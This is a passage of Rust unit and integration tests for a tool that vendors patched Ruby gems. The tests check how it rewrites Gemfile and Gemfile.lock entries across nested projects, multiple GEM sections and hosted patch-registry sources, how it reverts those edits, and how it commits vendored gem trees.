    /// What the rule leaves as it was: a gem the nested `Gemfile` declares
    /// itself, a gem no loaded project locks, a direct dependency declared
    /// out of sight somewhere other than the loaded manifest, and a root
    /// manifest outside a git checkout, which is not read.
    #[tokio::test]
    async fn a_gem_the_loaded_project_does_not_own_is_wired_as_before() {
        let root = (GEMFILE_TRANSITIVE, LOCK_TRANSITIVE);
        let vendored = |outcome: VendorOutcome| {
            let (result, entry, _) = unwrap_done(outcome);
            assert!(result.success, "{:?}", result.error);
            assert!(entry.is_some());
        };
        let gemfile = |proj: &Path| std::fs::read_to_string(proj.join(GEMFILE)).unwrap();

        // Declared here: the line is rewritten where it stands.
        let declares = format!("{LOADS_ROOT}gem \"rack\", \"~> 3.1\"\n");
        let (_tmp, proj, installed, blobs, record) =
            nested_fixture(&declares, LOCK_DIRECT, root, true).await;
        assert!(gem_lock_refusals(&proj, &["pkg:gem/rack@3.2.6"])
            .await
            .is_empty());
        vendored(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert!(
            gemfile(&proj).contains(&format!(
                "gem \"rack\", \"3.2.6\", path: \"{}\"",
                copy_rel()
            )),
            "{}",
            gemfile(&proj)
        );

        // The root project does not lock rack: the block goes here.
        let without = LOCK_TRANSITIVE.replace("    rack (3.2.6)\n      base64 (>= 0.1.0)\n", "");
        let (_tmp, proj, installed, blobs, record) = nested_fixture(
            LOADS_ROOT,
            LOCK_TRANSITIVE,
            (GEMFILE_TRANSITIVE, &without),
            true,
        )
        .await;
        vendored(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert!(gemfile(&proj).contains(MANAGED_OPEN), "{}", gemfile(&proj));

        // A direct dependency the root manifest does not declare is
        // declared out of sight somewhere else: the refusal it had.
        let (_tmp, proj, installed, blobs, record) =
            nested_fixture(LOADS_ROOT, LOCK_DIRECT, root, true).await;
        let (code, detail) =
            unwrap_refused(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert_eq!(code, GEMFILE_DECLARATION_NOT_EDITABLE);
        assert!(detail.contains("as a direct dependency"), "{detail}");

        // No checkout: a manifest above the project is not read.
        let (_tmp, proj, installed, blobs, record) =
            nested_fixture(LOADS_ROOT, LOCK_TRANSITIVE, root, false).await;
        vendored(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert!(gemfile(&proj).contains(MANAGED_OPEN), "{}", gemfile(&proj));
    }

    /// A nested project that already holds a managed block for a gem the
    /// root project locks (an earlier release, or a run outside a
    /// checkout): the block is a second declaration beside the root's. It
    /// is neither reported as vendored nor moved to a newer patch, and the
    /// detail names the rollback.
    #[tokio::test]
    async fn a_managed_block_beside_a_loaded_projects_is_left_and_named() {
        let root = (GEMFILE_TRANSITIVE, LOCK_TRANSITIVE);
        let (_tmp, proj, installed, blobs, record) =
            nested_fixture(LOADS_ROOT, LOCK_TRANSITIVE, root, false).await;
        let (result, _, _) =
            unwrap_done(run_vendor(&proj, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let read = |file: &str| std::fs::read_to_string(proj.join(file)).unwrap();
        let (gemfile, lock) = (read(GEMFILE), read(GEMFILE_LOCK));
        assert!(gemfile.contains(MANAGED_OPEN), "{gemfile}");

        let repo = proj.parent().unwrap();
        std::fs::create_dir_all(repo.join(".git")).unwrap();
        std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        let newer = PatchRecord {
            uuid: UUID2.to_string(),
            ..record.clone()
        };
        // The block as vendor wrote it, and as `rubocop -a` wraps a long
        // line (#2782): a block of its own either way.
        let wrapped = gemfile.replace(", require: false", ",\n                require: false");
        assert_ne!(wrapped, gemfile);
        for gemfile in [&gemfile, &wrapped] {
            std::fs::write(proj.join(GEMFILE), gemfile).unwrap();
            for record in [&record, &newer] {
                let (code, detail) =
                    unwrap_refused(run_vendor(&proj, &blobs, &installed, record, false).await);
                assert_eq!(code, GEM_LOADED_PROJECT_OWNS);
                assert!(
                    detail.starts_with(
                        "Gemfile holds the managed block an earlier vendored run added for \
                         rack, and it loads ../Gemfile with `eval_gemfile`, whose lock \
                         ../Gemfile.lock locks rack too: "
                    ) && detail.contains("Run `socket-patch rollback pkg:gem/rack@3.2.6` here"),
                    "{detail}"
                );
                assert_pair(&proj, gemfile, &lock).await;
                assert!(!proj.join(format!(".socket/vendor/gem/{UUID2}")).exists());
            }
        }
    }

    #[test]
    fn a_line_between_the_fence_lines_is_inside_the_managed_block() {
        let block = format!(
            "gem \"puma\"\n{MANAGED_OPEN}\r\ngem \"rack\", \"3.2.6\",\n  path: \"x\"\n\
             {MANAGED_CLOSE}\ngem \"rake\"\n"
        );
        let inside: Vec<bool> = (0..7).map(|i| inside_managed_fence(&block, i)).collect();
        assert_eq!(inside, [false, false, true, true, false, false, false]);
        // Fence lines that do not pair up enclose nothing.
        let stray = format!("{MANAGED_CLOSE}\ngem \"rack\"\n{MANAGED_OPEN}\n");
        assert!(!inside_managed_fence(&stray, 1));
        assert!(!inside_managed_fence("gem \"rack\"\n", 0));
    }

    /// The hosted→vendored takeover of a gem whose hosted line an earlier
    /// scan added to the nested `Gemfile`: restored, the `Gemfile` holds no
    /// declaration of it, and the gem is the loaded project's. The
    /// takeover is told before it restores anything, so the pin stays.
    #[tokio::test]
    async fn takeover_preflight_leaves_a_loaded_projects_gem_hosted() {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path();
        std::fs::create_dir_all(repo.join(".git")).unwrap();
        std::fs::write(repo.join(".git/HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(
            repo.join(GEMFILE),
            "source \"https://rubygems.org\"\n\ngem \"puma\"\n",
        )
        .unwrap();
        std::fs::write(
            repo.join(GEMFILE_LOCK),
            "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.0.0)\n    rails \
             (7.0.0)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  puma\n\nBUNDLED WITH\n   2.4.0\n",
        )
        .unwrap();
        let dir = repo.join("app");
        std::fs::create_dir_all(&dir).unwrap();
        let gemfile = format!(
            "{LOADS_ROOT}gem \"rails\", \"7.0.0\", source: \"{TAKEOVER_IDX}\", require: false \
             # added by socket-patch (transitive dependency)\n"
        );
        std::fs::write(dir.join(GEMFILE), &gemfile).unwrap();
        std::fs::write(dir.join(GEMFILE_LOCK), hosted_takeover_lock()).unwrap();
        let pin = crate::patch::redirect::upstream::HostedPin {
            purl: "pkg:gem/rails@7.0.0".to_string(),
            uuid: UUID.to_string(),
            files: vec![GEMFILE.to_string(), GEMFILE_LOCK.to_string()],
        };
        let opts = crate::patch::redirect::upstream::RestoreOptions {
            dry_run: false,
            offline: true,
            patch_server_origins: Vec::new(),
            bun_lockb: true,
            unwound_roots: Vec::new(),
        };
        let refusal = gem_vendor_target_preflight(&dir, "pkg:gem/rails@7.0.0", &pin, &opts).await;
        let (code, detail) = refusal.expect("the gem is the loaded project's");
        assert_eq!(code, GEM_LOADED_PROJECT_OWNS);
        // The hosted line is still in the Gemfile: the way on starts with
        // the rollback that takes it out, or the root project's block
        // would be a second declaration beside it.
        assert!(
            detail.starts_with(
                "Gemfile holds the line a hosted scan added for rails, and it loads \
                 ../Gemfile with `eval_gemfile`"
            ) && detail.contains(
                "Run `socket-patch rollback pkg:gem/rails@7.0.0` here to take the line out, \
                 then vendor rails in the project of ../Gemfile"
            ),
            "{detail}"
        );
        assert_eq!(std::fs::read_to_string(dir.join(GEMFILE)).unwrap(), gemfile);
        assert_eq!(
            std::fs::read_to_string(dir.join(GEMFILE_LOCK)).unwrap(),
            hosted_takeover_lock()
        );
    }

    // ── #779: a gem outside the lock's first GEM section ──────────────────

    /// Bundler 2.2+ writes one GEM section per rubygems source, sorted by
    /// remote, so a private source can put rubygems.org second.
    const GEMFILE_TWO_SOURCES: &str = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n\nsource \"https://gems.example.com\" do\n  gem \"aaa-internal\"\nend\n";
    const LOCK_TWO_SOURCES: &str = "GEM\n  remote: https://gems.example.com/\n  specs:\n    aaa-internal (1.0.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  aaa-internal!\n  puma\n  rack (~> 3.1)\n\nBUNDLED WITH\n   2.5.22\n";

    /// Bundler's own re-lock of [`LOCK_TWO_SOURCES`] with rack path-sourced
    /// (shape verified against bundler 4.0.17 `bundle lock --local`).
    fn expected_lock_two_sources() -> String {
        format!(
            "PATH\n  remote: {rel}\n  specs:\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n\nGEM\n  remote: https://gems.example.com/\n  specs:\n    aaa-internal (1.0.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  aaa-internal!\n  puma\n  rack (= 3.2.6)!\n\nBUNDLED WITH\n   2.5.22\n",
            rel = copy_rel()
        )
    }

    /// #779: the spec sits in the second GEM section. It used to fail with
    /// "GEM specs has no entry" although the lock lists it.
    #[test]
    fn edit_lock_lifts_spec_from_second_gem_section() {
        let edit = edit_lock(LOCK_TWO_SOURCES, "rack", "3.2.6", &copy_rel()).unwrap();
        assert_eq!(edit.text, expected_lock_two_sources());
        assert!(!edit.rewired_ours);
        assert_eq!(
            edit.removed_spec_block,
            vec!["    rack (3.2.6)", "      base64 (>= 0.1.0)"]
        );
        assert_eq!(
            edit.source_remote.as_deref(),
            Some("  remote: https://rubygems.org/")
        );
    }

    /// #2075: what counts as "the lock resolves this version". A spec
    /// entry in any section does, the portable gem or a platform build of
    /// it; a dependency subline, a DEPENDENCIES or CHECKSUMS entry, another
    /// version or a gem whose name only starts the same does not.
    #[test]
    fn listed_specs_reads_spec_entries_of_every_section() {
        let lists =
            |lock: &str, name: &str, version: &str| listed_specs(lock).contains(&(name, version));
        assert!(lists(LOCK_DIRECT, "rack", "3.2.6"));
        assert!(lists(LOCK_TWO_SOURCES, "rack", "3.2.6"));
        let crlf = LOCK_DIRECT.replace('\n', "\r\n");
        assert!(lists(&crlf, "rack", "3.2.6"));
        // Our own PATH section, a user's PATH or GIT section.
        assert!(lists(&expected_lock_two_sources(), "rack", "3.2.6"));
        let git = "GIT\n  remote: https://example.com/rack.git\n  revision: abc\n  specs:\n    rack (3.2.6)\n\nGEM\n  specs:\n\nDEPENDENCIES\n  rack!\n";
        assert!(lists(git, "rack", "3.2.6"));
        // A platform build of the version is still that version.
        let platform = "GEM\n  remote: https://rubygems.org/\n  specs:\n    ffi (1.17.2-x86_64-linux-gnu)\n\nCHECKSUMS\n  rake (13.0.6) sha256=00\n";
        assert!(lists(platform, "ffi", "1.17.2"));

        assert!(!lists(LOCK_DIRECT, "rack", "3.2.5"));
        assert!(!lists(LOCK_DIRECT, "rack", "3.2"));
        assert!(!lists(LOCK_DIRECT, "rack", "3.2.60"));
        assert!(!lists(LOCK_DIRECT, "rac", "3.2.6"));
        // `nio4r (~> 2.0)` and `base64 (>= 0.1.0)` are dependency sublines.
        assert!(!lists(LOCK_DIRECT, "base64", ">= 0.1.0"));
        assert!(!lists(platform, "ffi", "1.17"));
        assert!(!lists(platform, "rake", "13.0.6"));
        assert!(!lists("", "rack", "3.2.6"));
    }

    /// #2075: the refusals name exactly the gem purls the lock doesn't
    /// resolve, qualified or not, and leave every other ecosystem alone.
    #[tokio::test]
    async fn version_not_locked_refusals_name_only_unlocked_gems() {
        let tmp = tempfile::tempdir().unwrap();
        std::fs::write(tmp.path().join(GEMFILE), GEMFILE_DIRECT).unwrap();
        std::fs::write(tmp.path().join(GEMFILE_LOCK), LOCK_DIRECT).unwrap();
        let purls = [
            "pkg:gem/rack@3.2.6",
            "pkg:gem/rack@2.2.8",
            "pkg:gem/rake@13.0.6?platform=ruby",
            "pkg:gem/puma@6.4.2?platform=ruby",
            "pkg:npm/rake@13.0.6",
        ];
        let refused = gem_version_not_locked_refusals(tmp.path(), &purls).await;
        let names: Vec<&str> = refused.iter().map(|(purl, _)| purl.as_str()).collect();
        assert_eq!(
            names,
            ["pkg:gem/rack@2.2.8", "pkg:gem/rake@13.0.6?platform=ruby"]
        );
        for (_, (code, detail)) in &refused {
            assert_eq!(*code, GEM_VERSION_NOT_LOCKED);
            assert!(
                detail.contains("this project doesn't lock that version"),
                "{detail}"
            );
        }
        assert!(refused[0].1 .1.contains("does not resolve rack 2.2.8"));
    }

    /// With no readable lock, or a manifest bundler doesn't load, nothing
    /// is judged here: the backend's own refusal names the real problem.
    #[tokio::test]
    async fn version_not_locked_refusals_leave_other_problems_to_the_backend() {
        let purls = ["pkg:gem/rake@13.0.6"];
        let no_lock = tempfile::tempdir().unwrap();
        std::fs::write(no_lock.path().join(GEMFILE), GEMFILE_DIRECT).unwrap();
        assert!(gem_version_not_locked_refusals(no_lock.path(), &purls)
            .await
            .is_empty());

        let gems_rb = tempfile::tempdir().unwrap();
        std::fs::write(gems_rb.path().join(GEMFILE), GEMFILE_DIRECT).unwrap();
        std::fs::write(gems_rb.path().join(GEMFILE_LOCK), LOCK_DIRECT).unwrap();
        std::fs::write(gems_rb.path().join("gems.rb"), GEMFILE_DIRECT).unwrap();
        assert!(gem_manifest_refusal(gems_rb.path()).await.is_some());
        assert!(gem_version_not_locked_refusals(gems_rb.path(), &purls)
            .await
            .is_empty());
    }

    /// The first-section case keeps its ledger shape: no source remote is
    /// recorded, so ledgers written before #779 and after it agree.
    #[test]
    fn edit_lock_first_gem_section_records_no_source_remote() {
        let edit = edit_lock(LOCK_DIRECT, "rack", "3.2.6", &copy_rel()).unwrap();
        assert_eq!(edit.source_remote, None);
        let (original, _new) = lock_record_lines(&edit);
        assert!(original.iter().all(|l| !l.starts_with("  remote: ")));
    }

    /// SECURITY/fail-closed: the same `name (version)` in two GEM sections
    /// means the lock disagrees with bundler's one-spec-per-gem model.
    /// Lifting either copy would be a guess.
    #[test]
    fn edit_lock_spec_in_two_gem_sections_fails_closed() {
        let lock = LOCK_TWO_SOURCES.replace(
            "    aaa-internal (1.0.0)\n",
            "    aaa-internal (1.0.0)\n    rack (3.2.6)\n",
        );
        let err = edit_lock(&lock, "rack", "3.2.6", &copy_rel())
            .err()
            .expect("a spec listed in two GEM sections must fail closed");
        assert!(err.contains("more than one GEM section"), "{err}");
    }

    /// SECURITY/fail-closed: a platform-suffixed sibling in ANOTHER GEM
    /// section is still a lock that disagrees with the install.
    #[test]
    fn edit_lock_platform_sibling_in_other_gem_section_fails_closed() {
        let lock = LOCK_TWO_SOURCES.replace(
            "    aaa-internal (1.0.0)\n",
            "    aaa-internal (1.0.0)\n    rack (3.2.6-x86_64-linux)\n",
        );
        let err = edit_lock(&lock, "rack", "3.2.6", &copy_rel())
            .err()
            .expect("a platform sibling in any GEM section must fail closed");
        assert!(err.contains("platform-suffixed"), "{err}");
    }

    /// #779 end to end: vendor a gem from the second GEM section, then
    /// revert. The lock is Bundler's canonical form while vendored, and
    /// revert puts the spec back into the section it came from, restoring
    /// the original bytes exactly.
    #[tokio::test]
    async fn second_gem_section_vendor_and_revert_round_trip() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TWO_SOURCES, LOCK_TWO_SOURCES).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let entry = entry.unwrap();
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_two_sources()
        );

        // Idempotent re-run: nothing to change.
        let lock_before = tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap();
        let (r2, _e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r2.success, "{:?}", r2.error);
        assert_eq!(
            tokio::fs::read(root.join(GEMFILE_LOCK)).await.unwrap(),
            lock_before
        );

        let outcome = revert_gem(&entry, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "clean revert must not report drift: {:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
            GEMFILE_TWO_SOURCES
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_TWO_SOURCES,
            "revert must restore the spec into the second GEM section"
        );
    }

    /// Re-vendor to a newer patch uuid (the spec now lives in our PATH
    /// section) keeps the source section recorded by the first run, so a
    /// later revert still targets the second GEM section.
    #[test]
    fn revert_lock_text_targets_recorded_gem_section() {
        let edit = edit_lock(LOCK_TWO_SOURCES, "rack", "3.2.6", &copy_rel()).unwrap();
        let (original, new) = lock_record_lines(&edit);
        assert_eq!(
            revert_lock_text(&edit.text, &original, &new).as_deref(),
            Some(LOCK_TWO_SOURCES)
        );
        // A regenerated lock that already put rack back into its section is
        // converged, not drifted.
        assert!(lock_record_converged(LOCK_TWO_SOURCES, &original, &new));
        // The recorded section vanished (the source was dropped): drift,
        // never a guess at another section.
        let gone = edit.text.replace(
            "  remote: https://rubygems.org/\n",
            "  remote: https://mirror.example/\n",
        );
        assert_eq!(revert_lock_text(&gone, &original, &new), None);
        assert!(!lock_record_converged(
            &LOCK_TWO_SOURCES.replace("https://rubygems.org/", "https://mirror.example/"),
            &original,
            &new
        ));
    }

    /// #779 re-vendor: a superseding patch uuid lifts the spec out of our
    /// own PATH section, and the carried-forward original still names the
    /// second GEM section, so revert restores the pre-vendor bytes.
    #[tokio::test]
    async fn second_gem_section_revendor_then_revert_restores_original() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TWO_SOURCES, LOCK_TWO_SOURCES).await;
        let (r1, e1, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(r1.success, "{:?}", r1.error);
        let entry1 = e1.unwrap();

        let mut record2 = record.clone();
        record2.uuid = "0e1f2a3b-4c5d-4e6f-8a7b-9c0d1e2f3a4b".to_string();
        let (r2, e2, _) = unwrap_done(run_vendor(&root, &blobs, &installed, &record2, false).await);
        assert!(r2.success, "re-vendor must succeed: {:?}", r2.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_two_sources().replace(UUID, &record2.uuid)
        );

        let mut entry2 = e2.unwrap();
        carry_forward_originals(&entry1, &mut entry2);
        let outcome = revert_gem(&entry2, &root, false).await;
        assert!(outcome.success, "{:?}", outcome.error);
        assert!(
            !outcome
                .warnings
                .iter()
                .any(|w| w.code == "vendor_lock_entry_drifted"),
            "{:?}",
            outcome.warnings
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_TWO_SOURCES
        );
    }

    // ── #2090: a hosted gem's section sorts ahead of the upstream one ─────

    /// What a hosted scan of puma does to a lock: puma's spec moves into a
    /// GEM section of its own whose remote is the patch registry at
    /// `origin`, and its DEPENDENCIES entry gains the `!` source pin.
    /// Bundler sorts that section ahead of `https://rubygems.org/`.
    fn with_puma_hosted(lock: &str, origin: &str) -> String {
        let hosted = format!(
            "GEM\n  remote: {origin}/patch-registry/gem/tok123/2fc039c8-b97d-545c-b447-879e2b468dfe/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n\nGEM\n  remote: https://rubygems.org/\n  specs:\n"
        );
        let out = lock
            .replacen(
                "GEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n",
                &hosted,
                1,
            )
            .replacen("\n  puma\n", "\n  puma!\n", 1);
        assert!(
            out.contains(&hosted) && out.contains("\n  puma!\n"),
            "the fixture must move puma to a hosted section:\n{out}"
        );
        out
    }

    /// #2090: rack was vendored out of the lock's only GEM section, so its
    /// record names no section. A hosted scan of puma then put a patch
    /// registry section first. Revert must restore rack into the
    /// rubygems.org section it came from, not into puma's.
    #[test]
    fn revert_lock_text_skips_a_hosted_gem_section() {
        let edit = edit_lock(LOCK_DIRECT, "rack", "3.2.6", &copy_rel()).unwrap();
        assert_eq!(edit.source_remote, None);
        let (original, new) = lock_record_lines(&edit);
        // Socket's own host, and a self-hosted or mock patch server.
        for origin in ["https://patch.socket.dev", "http://127.0.0.1:8791"] {
            let both = with_puma_hosted(&edit.text, origin);
            let want = with_puma_hosted(LOCK_DIRECT, origin);
            assert_eq!(
                revert_lock_text(&both, &original, &new).as_deref(),
                Some(want.as_str()),
                "{origin}"
            );
            // The reverted lock is the record's converged state, and the
            // corrupt one (rack in puma's section) is not.
            assert!(lock_record_converged(&want, &original, &new), "{origin}");
            let corrupt = want
                .replacen("    rack (3.2.6)\n      base64 (>= 0.1.0)\n", "", 1)
                .replacen(
                    "      nio4r (~> 2.0)\n",
                    "      nio4r (~> 2.0)\n    rack (3.2.6)\n      base64 (>= 0.1.0)\n",
                    1,
                );
            assert!(
                !lock_record_converged(&corrupt, &original, &new),
                "{origin}"
            );
        }
    }

    /// #2090: with every upstream spec vendored or hosted, bundler still
    /// writes the rubygems.org section (empty), and revert restores into
    /// it. A lock with nothing but hosted sections has no section the
    /// block could have come from: drift, never a guess.
    #[test]
    fn revert_lock_text_never_restores_into_a_hosted_only_lock() {
        let rack_only = "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (3.2.6)\n\nPLATFORMS\n  ruby\n\nDEPENDENCIES\n  rack (~> 3.1)\n\nBUNDLED WITH\n   2.5.22\n";
        let edit = edit_lock(rack_only, "rack", "3.2.6", &copy_rel()).unwrap();
        let (original, new) = lock_record_lines(&edit);
        let hosted_section = "GEM\n  remote: https://patch.socket.dev/patch-registry/gem/tok123/2fc039c8-b97d-545c-b447-879e2b468dfe/\n  specs:\n    puma (6.4.2)\n\n";
        let with_hosted = |lock: &str| lock.replacen("GEM\n", &format!("{hosted_section}GEM\n"), 1);
        assert_eq!(
            revert_lock_text(&with_hosted(&edit.text), &original, &new),
            Some(with_hosted(rack_only))
        );
        let hosted_only = edit.text.replacen(
            "  remote: https://rubygems.org/\n",
            "  remote: https://patch.socket.dev/patch-registry/gem/tok123/2fc039c8-b97d-545c-b447-879e2b468dfe/\n",
            1,
        );
        assert_eq!(revert_lock_text(&hosted_only, &original, &new), None);
    }

    /// #2090: a GEM section that merges a patch registry remote with an
    /// upstream one (the bundler < 2.2 lock layout) still holds upstream
    /// specs, so it is where an unrecorded block goes back.
    #[test]
    fn revert_lock_text_keeps_a_merged_gem_section() {
        let edit = edit_lock(LOCK_DIRECT, "rack", "3.2.6", &copy_rel()).unwrap();
        let (original, new) = lock_record_lines(&edit);
        let merge = |lock: &str| {
            lock.replacen(
                "  remote: https://rubygems.org/\n",
                "  remote: https://patch.socket.dev/patch-registry/gem/tok123/2fc039c8-b97d-545c-b447-879e2b468dfe/\n  remote: https://rubygems.org/\n",
                1,
            )
        };
        assert_eq!(
            revert_lock_text(&merge(&edit.text), &original, &new),
            Some(merge(LOCK_DIRECT))
        );
    }

    /// #2090: only a gem patch registry marks a hosted gem's section. An
    /// upstream source whose URL merely has another Socket path shape is
    /// the user's own, and an unrecorded block goes back into it.
    #[test]
    fn revert_lock_text_keeps_a_section_that_is_not_a_gem_patch_registry() {
        let edit = edit_lock(LOCK_DIRECT, "rack", "3.2.6", &copy_rel()).unwrap();
        let (original, new) = lock_record_lines(&edit);
        let mirror = |lock: &str| {
            lock.replacen(
                "https://rubygems.org/",
                "https://mirror.example/patch/gem/2fc039c8-b97d-545c-b447-879e2b468dfe/",
                1,
            )
        };
        assert_eq!(
            revert_lock_text(&mirror(&edit.text), &original, &new),
            Some(mirror(LOCK_DIRECT))
        );
    }

    /// #2090: record and revert agree on what "no recorded section" means.
    /// A spec lifted from a hosted gem's section records that section even
    /// when it is the lock's first, so revert puts it back there and not
    /// into the first upstream section.
    #[test]
    fn edit_lock_records_a_hosted_source_section() {
        let lock = with_puma_hosted(LOCK_DIRECT, "https://patch.socket.dev");
        let hosted_remote = "  remote: https://patch.socket.dev/patch-registry/gem/tok123/2fc039c8-b97d-545c-b447-879e2b468dfe/";

        let rack = edit_lock(&lock, "rack", "3.2.6", &copy_rel()).unwrap();
        assert_eq!(
            rack.source_remote.as_deref(),
            Some("  remote: https://rubygems.org/")
        );
        let (original, new) = lock_record_lines(&rack);
        assert_eq!(
            revert_lock_text(&rack.text, &original, &new).as_deref(),
            Some(lock.as_str())
        );

        let puma_rel = copy_rel().replace("rack-3.2.6", "puma-6.4.2");
        let puma = edit_lock(&lock, "puma", "6.4.2", &puma_rel).unwrap();
        assert_eq!(puma.source_remote.as_deref(), Some(hosted_remote));
        let (original, new) = lock_record_lines(&puma);
        assert_eq!(
            revert_lock_text(&puma.text, &original, &new).as_deref(),
            Some(lock.as_str())
        );
    }

    /// A gem vendored as its own directory is committed whole (#2348): the
    /// files of the copy that an ignore rule matches are kept in the
    /// commit, or the gem is refused, as for a gem vendored as platform
    /// gems.
    mod committable_gem_trees {
        use super::*;
        use crate::vendor::test_support as ts;
        use crate::vendor::{check_vendored_artifact, ArtifactHealth};

        const AT: &str = "2026-06-09T00:00:00Z";
        /// The line of GitHub's stock `Rails.gitignore` that matches a file
        /// gems ship, and one more of its patterns.
        const RAILS_RULES: &str = ".rspec\n*.log\n";
        const RSPEC: &str = ".rspec";

        fn copy(root: &Path) -> PathBuf {
            root.join(copy_rel())
        }

        fn uuid_dir(root: &Path) -> PathBuf {
            root.join(format!(".socket/vendor/gem/{UUID}"))
        }

        /// A project and a service that serves a gem of `files` beside the
        /// patched `lib/rack.rb`.
        async fn project_serving(
            files: &[(&str, &[u8])],
        ) -> (
            tempfile::TempDir,
            PathBuf,
            PatchRecord,
            wiremock::MockServer,
            VendorServiceConfig,
        ) {
            let (tmp, root, _installed, _blobs, record) =
                fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
            let mut data = vec![("lib/rack.rb", PATCHED)];
            data.extend_from_slice(files);
            let gem = make_gem(&data);
            let server = wiremock::MockServer::start().await;
            let stub = Some((SERVICE_STUB, sri_sha512(SERVICE_STUB)));
            let stub = stub.as_ref().map(|(bytes, sri)| (*bytes, sri.as_str()));
            mount_gem_granted(&server, &gem, &sri_sha512(&gem), stub).await;
            let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
            (tmp, root, record, server, cfg)
        }

        async fn vendor(
            root: &Path,
            record: &PatchRecord,
            cfg: &VendorServiceConfig,
            dry_run: bool,
        ) -> VendorOutcome {
            let blobs = root.join("no-blobs");
            let sources = PatchSources::blobs_only(&blobs);
            let install = missing_install(root);
            ts::vendor_gem(
                PURL,
                &install,
                root,
                record,
                &sources,
                AT,
                dry_run,
                false,
                Some(cfg),
            )
            .await
        }

        /// Vendor, persist the entry, and hand back the ledger's copy.
        async fn vendor_and_persist(
            root: &Path,
            record: &PatchRecord,
            cfg: &VendorServiceConfig,
        ) -> (VendorEntry, Vec<VendorWarning>) {
            let (result, entry, warnings) = unwrap_done(vendor(root, record, cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            ts::persist(root, PURL, entry.expect("a ledger entry")).await;
            let entry = crate::vendor::load_state(root).await.unwrap().entries[PURL].clone();
            (entry, warnings)
        }

        fn git(root: &Path, args: &[&str]) {
            git_with_autocrlf(root, "false", args);
        }

        /// Clone the commit of `root` into `dest`, checked out under
        /// `core.autocrlf` = `autocrlf`.
        fn clone(root: &Path, autocrlf: &str, dest: &Path) {
            let dest = dest.to_string_lossy();
            git_with_autocrlf(root, autocrlf, &["clone", "-q", ".", &dest]);
        }

        fn git_with_autocrlf(root: &Path, autocrlf: &str, args: &[&str]) {
            let git = crate::utils::process::resolve_tool("git").expect("git");
            let out = std::process::Command::new(git)
                .arg("-C")
                .arg(root)
                .env("GIT_CONFIG_GLOBAL", "/dev/null")
                .env("GIT_CONFIG_SYSTEM", "/dev/null")
                .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
                .args(["-c", &format!("core.autocrlf={autocrlf}")])
                .args(["-c", "core.eol=lf"])
                .args(["-c", "commit.gpgsign=false"])
                .args(args)
                .output()
                .expect("git runs");
            assert!(
                out.status.success(),
                "git {args:?}: {}",
                String::from_utf8_lossy(&out.stderr)
            );
        }

        fn metadata() -> [(&'static str, &'static str); 2] {
            [
                (".gitignore", "!*\n"),
                (".gitattributes", crate::vendor::npm_dir::UUID_GITATTRIBUTES),
            ]
        }

        async fn text(path: PathBuf) -> String {
            tokio::fs::read_to_string(&path)
                .await
                .unwrap_or_else(|e| panic!("{}: {e}", path.display()))
        }

        /// The report's gem case: a project rule (`.rspec`, from GitHub's
        /// `Rails.gitignore`) matches a file the gem ships. The uuid dir's
        /// own `.gitignore` re-includes it, so the commit holds the whole
        /// copy and a fresh clone passes the check the vendoring checkout
        /// passes.
        #[tokio::test]
        async fn a_file_a_project_rule_ignores_reaches_a_fresh_clone() {
            let (tmp, root, record, _server, cfg) =
                project_serving(&[(RSPEC, b"--color\n"), ("spec/run.log", b"ok\n")]).await;
            if ts::git_project(&root, RAILS_RULES).is_none() {
                return; // no git, nothing to commit
            }
            let (entry, warnings) = vendor_and_persist(&root, &record, &cfg).await;
            assert!(
                !warnings.iter().any(|w| w.code.contains("gitignore")),
                "{warnings:?}"
            );
            for (file, want) in metadata() {
                assert_eq!(text(uuid_dir(&root).join(file)).await, want, "{file}");
            }
            let ignored: Vec<String> = [RSPEC, "spec/run.log"]
                .iter()
                .map(|file| format!("{}/{file}", copy_rel()))
                .collect();
            assert_eq!(
                crate::vendor::npm_dir::gitignored(&root, &ignored).await,
                None,
